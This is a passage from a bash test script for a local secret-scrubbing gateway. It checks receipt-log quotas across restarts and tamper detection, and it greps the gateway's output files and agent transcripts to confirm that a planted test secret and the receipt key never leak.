  local head=""; [ -n "$1" ] && head=",\"head\":$1"
  rm -f "$W/rc-state/manifest.json" "$W/rc-state/env"
  printf '{"name":"PLANT","value":"%s","hosts":["api.example.test"],"quota":2}\n{"receipts":{"key_hex":"%s"%s}}\n' "$VALUE" "$RKEY" "$head" |
    HUSHPORTER_GATE_TEST_UPSTREAM="http://127.0.0.1:$UPORT" .build/debug/hushporter-gate serve --port 0 --receipt-head-lines --state "$W/rc-state" > "$2" 2>&1 & RCG=$!
  GATE="$GATE $RCG"
  for _ in $(seq 50); do [ -s "$W/rc-state/manifest.json" ] && break; kill -0 $RCG 2>/dev/null || break; /bin/sleep 0.1; done
}
rcstop() { kill -TERM $RCG 2>/dev/null; wait $RCG 2>/dev/null || true; }
rcget() { RCPH=$(/usr/bin/python3 -c "import json,sys;print(json.load(open(sys.argv[1]))['keys'][0]['placeholder'])" "$W/rc-state/manifest.json")
  curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $RCPH" "http://127.0.0.1:$(port_of "$W/rc-state")/api.example.test/v1/models"; }
rcgate "" "$W/rc1.out"
a=$(rcget); b=$(rcget); rcstop
H1=$(lasthead "$W/rc1.out")
rcgate "$H1" "$W/rc2.out"
c=$(rcget); rcstop
[ "$a$b$c" = "200200429" ] && grep -q 'requests in its receipt log' "$W/rc-state/audit.log" &&
  echo "ok   receipts: a quota of 2 counts across a restart (200 200, then 429)" || { echo "FAIL quota across restart: $a $b $c"; fail=1; }
H2=$(lasthead "$W/rc2.out")
cp "$W/rc-state/receipts.jsonl" "$W/rc-full.jsonl"
sed -i '' '$d' "$W/rc-state/receipts.jsonl"
rcgate "$H2" "$W/rc3.out"; /bin/sleep 0.5
if kill -0 $RCG 2>/dev/null; then echo "FAIL receipts: started on a log cut below its head"; fail=1; rcstop
else grep -q 'does not verify at line' "$W/rc3.out" && echo "ok   receipts: a log cut below the stored head stops the start" || { echo "FAIL cut log: $(cat "$W/rc3.out")"; fail=1; }; fi
cp "$W/rc-full.jsonl" "$W/rc-state/receipts.jsonl"
rcgate "$H1" "$W/rc4.out"
if [ -s "$W/rc-state/manifest.json" ] && kill -0 $RCG 2>/dev/null && [ "$(lasthead "$W/rc4.out")" = "$H2" ]; then
  echo "ok   receipts: a head that lags the log starts, and the gate prints the head it caught up to"; else echo "FAIL lagging head: $(cat -v "$W/rc4.out")"; fail=1; fi
rcstop
rkleaks=$( { grep -rlF -f "$W/rkeyneedle" "$W"/*.trace "$W"/*.body "$W/gate.out" "$W/state" "$W"/rc*.out "$W/rc-state" 2>/dev/null || true; } | { grep -c . || true; } | tr -d ' ')
[ "$rkleaks" = 0 ] && echo "ok   the receipt key is in no gate file or output" || { echo "FAIL the receipt key reached $rkleaks files"; fail=1; }

# Positive control: the upstream really got the value (allowed + trailing-dot + mcp + relay + approval + intercept).
pc=$(grep -cF -f "$W/needle" "$W/upstream.log" || true)
[ "$pc" -ge 3 ] && echo "ok   positive control: upstream saw the value $pc times" || { echo "FAIL positive control ($pc)"; fail=1; }
# The reflection: upstream echoed the header back; the agent must see the scrub mark instead.
grep -q '\[secret PLANT\]' "$W/allowed.body" && echo "ok   reflected value came back as [secret PLANT]" || { echo "FAIL no scrub mark"; fail=1; }

# Negative search: agent side, gate files, transcripts. (grep -l finding nothing is the success case.)
set +eo pipefail
leaks=$(grep -rlF -f "$W/needle" "$W"/*.trace "$W"/*.body "$W/gate.out" "$W/state" "$W/relay.out" "$W/relay-state" "$W/appr.out" "$W/appr-state" "$W/appr.page" "$W/int.out" "$W/int-state" "$W"/check*.out "$W/check-state" "$W"/peer*.out "$W"/peer*-state "$W/ops.out" "$W/ops-state" "$W/mint-state" "$W/cons.out" "$W/cons-state" "$W/dpop.out" "$W/dpop-state" "$W"/rc*.out "$W/rc-state" 2>/dev/null | { grep -c . || true; } | tr -d ' ')
tx=$( { /usr/bin/find "$HOME/.claude/projects" -type f -newer "$W/start" -print0 2>/dev/null | xargs -0 grep -lF -f "$W/needle" 2>/dev/null || true; } | { grep -c . || true; } | tr -d ' ')
echo "transcript files written during the check: $(/usr/bin/find "$HOME/.claude/projects" -type f -newer "$W/start" 2>/dev/null | wc -l | tr -d ' ')"
sleaks=$(grep -rlF -f "$W/shaped" "$W"/*.trace "$W"/*.body "$W/gate.out" "$W/state" 2>/dev/null | { grep -c . || true; } | tr -d ' ')
echo "agent-side and gate files containing the shaped token: $sleaks"
tleaks=$(grep -rlF -f "$W/needle2" "$W"/*.trace "$W"/*.body "$W/tpl.out" "$W/tpl-state" 2>/dev/null | { grep -c . || true; } | tr -d ' ')
echo "agent-side and gate files containing a template input or the built header: $tleaks"
[ "$tleaks" = 0 ] || fail=1
[ "$sleaks" = 0 ] || fail=1
echo "agent-side and gate files containing the value: $leaks"
echo "transcript files containing the value: $tx"
[ "$leaks" = 0 ] && [ "$tx" = 0 ] || fail=1
echo "audit lines: $(wc -l < "$W/state/audit.log" | tr -d ' ')"
[ $fail = 0 ] && echo "LEAKCHECK PASS" || { echo "LEAKCHECK FAIL"; exit 1; }
